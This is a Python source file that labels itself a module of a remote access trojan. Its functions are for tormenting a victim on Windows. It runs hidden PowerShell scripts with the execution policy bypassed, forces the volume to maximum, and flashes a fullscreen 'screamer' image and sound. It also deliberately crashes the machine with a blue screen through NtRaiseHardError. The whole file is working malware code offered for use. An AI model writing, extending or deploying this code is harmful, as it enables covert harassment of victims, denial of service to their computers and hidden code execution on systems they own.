# Notify Module - User Interaction & Screamer
# Modular RAT component

import subprocess
import sys
import os
import base64
import tempfile
import shutil
import uuid
import ctypes
import time
import threading
from datetime import datetime

def show_notification(title, message):
    """Show system notification"""
    ps_script = f'''
[System.Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms') | Out-Null
$notify = New-Object System.Windows.Forms.NotifyIcon
$notify.Icon = [System.Drawing.SystemIcons]::Information
$notify.Visible = $true
$notify.BalloonTipTitle = '{title}'
$notify.BalloonTipText = '{message}'
$notify.BalloonTipIcon = 'Info'
$notify.ShowBalloonTip(5000)
Start-Sleep -Seconds 5
$notify.Dispose()
'''
    ps_file = os.path.join(tempfile.gettempdir(), f"notify_{uuid.uuid4().hex[:6]}.ps1")
    with open(ps_file, 'w') as f:
        f.write(ps_script)
    subprocess.Popen(['powershell', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', ps_file],
                    creationflags=0x08000000)
    return {"status": "ok"}

def show_message(title, text):
    """Show message box"""
    ctypes.windll.user32.MessageBoxW(0, text, title, 0x40)
    return {"status": "ok"}

def set_volume(level):
    """Set system volume (0-100)"""
    try:
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
        from comtypes import CLSCTX_ALL
        devices = AudioUtilities.GetSpeakers()
        interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
        volume = interface.QueryInterface(IAudioEndpointVolume)
        volume.SetMasterVolumeLevelScalar(level / 100, None)
        return {"status": "ok", "volume": level}
    except:
        # Fallback: keyboard simulation
        for _ in range(50):
            ctypes.windll.user32.keybd_event(0xAE, 0, 0, 0)
            ctypes.windll.user32.keybd_event(0xAE, 0, 2, 0)
        for _ in range(level // 2):
            ctypes.windll.user32.keybd_event(0xAF, 0, 0, 0)
            ctypes.windll.user32.keybd_event(0xAF, 0, 2, 0)
        return {"status": "ok", "volume": level}

def vol_max():
    return set_volume(100)

def vol_min():
    return set_volume(0)

def run_screamer(image_b64=None, sound_b64=None, duration=5):
    """Run screamer with image and/or sound"""
    if not image_b64 and not sound_b64:
        return {"error": "Need image or sound"}
    
    temp_dir = os.path.join(tempfile.gettempdir(), f"scr_{uuid.uuid4().hex[:6]}")
    os.makedirs(temp_dir, exist_ok=True)
    
    try:
        image_path = None
        if image_b64:
            image_path = os.path.join(temp_dir, "screamer.png")
            with open(image_path, 'wb') as f:
                f.write(base64.b64decode(image_b64))
        
        sound_path = None
        if sound_b64:
            sound_path = os.path.join(temp_dir, "screamer.mp3")
            with open(sound_path, 'wb') as f:
                f.write(base64.b64decode(sound_b64))
            vol_max()
        
        # Show fullscreen image and play sound
        ps_parts = ['Add-Type -AssemblyName System.Windows.Forms', 'Add-Type -AssemblyName presentationCore']
        
        if image_path:
            ps_parts.append(f'''
$form = New-Object Windows.Forms.Form
$form.FormBorderStyle = 'None'
$form.WindowState = 'Maximized'
$form.TopMost = $true
$form.BackColor = 'Black'
$pb = New-Object Windows.Forms.PictureBox
$pb.Dock = 'Fill'
$pb.SizeMode = 'Zoom'
$pb.ImageLocation = '{image_path.replace(chr(92), "/")}'
$form.Controls.Add($pb)
$form.Show()
''')
        
        if sound_path:
            ps_parts.append(f'''
$player = New-Object System.Windows.Media.MediaPlayer
$player.Open('{sound_path.replace(chr(92), "/")}')
$player.Play()
''')
        
        ps_parts.append(f'Start-Sleep -Seconds {duration}')
        
        ps_script = '\n'.join(ps_parts)
        ps_file = os.path.join(temp_dir, "screamer.ps1")
        with open(ps_file, 'w') as f:
            f.write(ps_script)
        
        subprocess.run(['powershell', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', ps_file],
                      creationflags=0x08000000, timeout=duration + 10)
        
        return {"status": "ok"}
    except Exception as e:
        return {"error": str(e)}
    finally:
        shutil.rmtree(temp_dir, ignore_errors=True)

def do_bsod():
    """Trigger BSOD"""
    try:
        ntdll = ctypes.windll.ntdll
        prev = ctypes.c_ulong()
        ntdll.RtlAdjustPrivilege(19, True, False, ctypes.byref(prev))
        ntdll.NtRaiseHardError(0xC0000022, 0, 0, 0, 6, ctypes.byref(ctypes.c_ulong()))
    except:
        pass
    return {"status": "ok"}

# CLI entry point
if __name__ == "__main__":
    import json
    if len(sys.argv) > 1:
        action = sys.argv[1]
        if action == "--notify" and len(sys.argv) > 3:
            print(json.dumps(show_notification(sys.argv[2], sys.argv[3])))
        elif action == "--message" and len(sys.argv) > 3:
            print(json.dumps(show_message(sys.argv[2], sys.argv[3])))
        elif action == "--volume" and len(sys.argv) > 2:
            print(json.dumps(set_volume(int(sys.argv[2]))))
        elif action == "--bsod":
            print(json.dumps(do_bsod()))
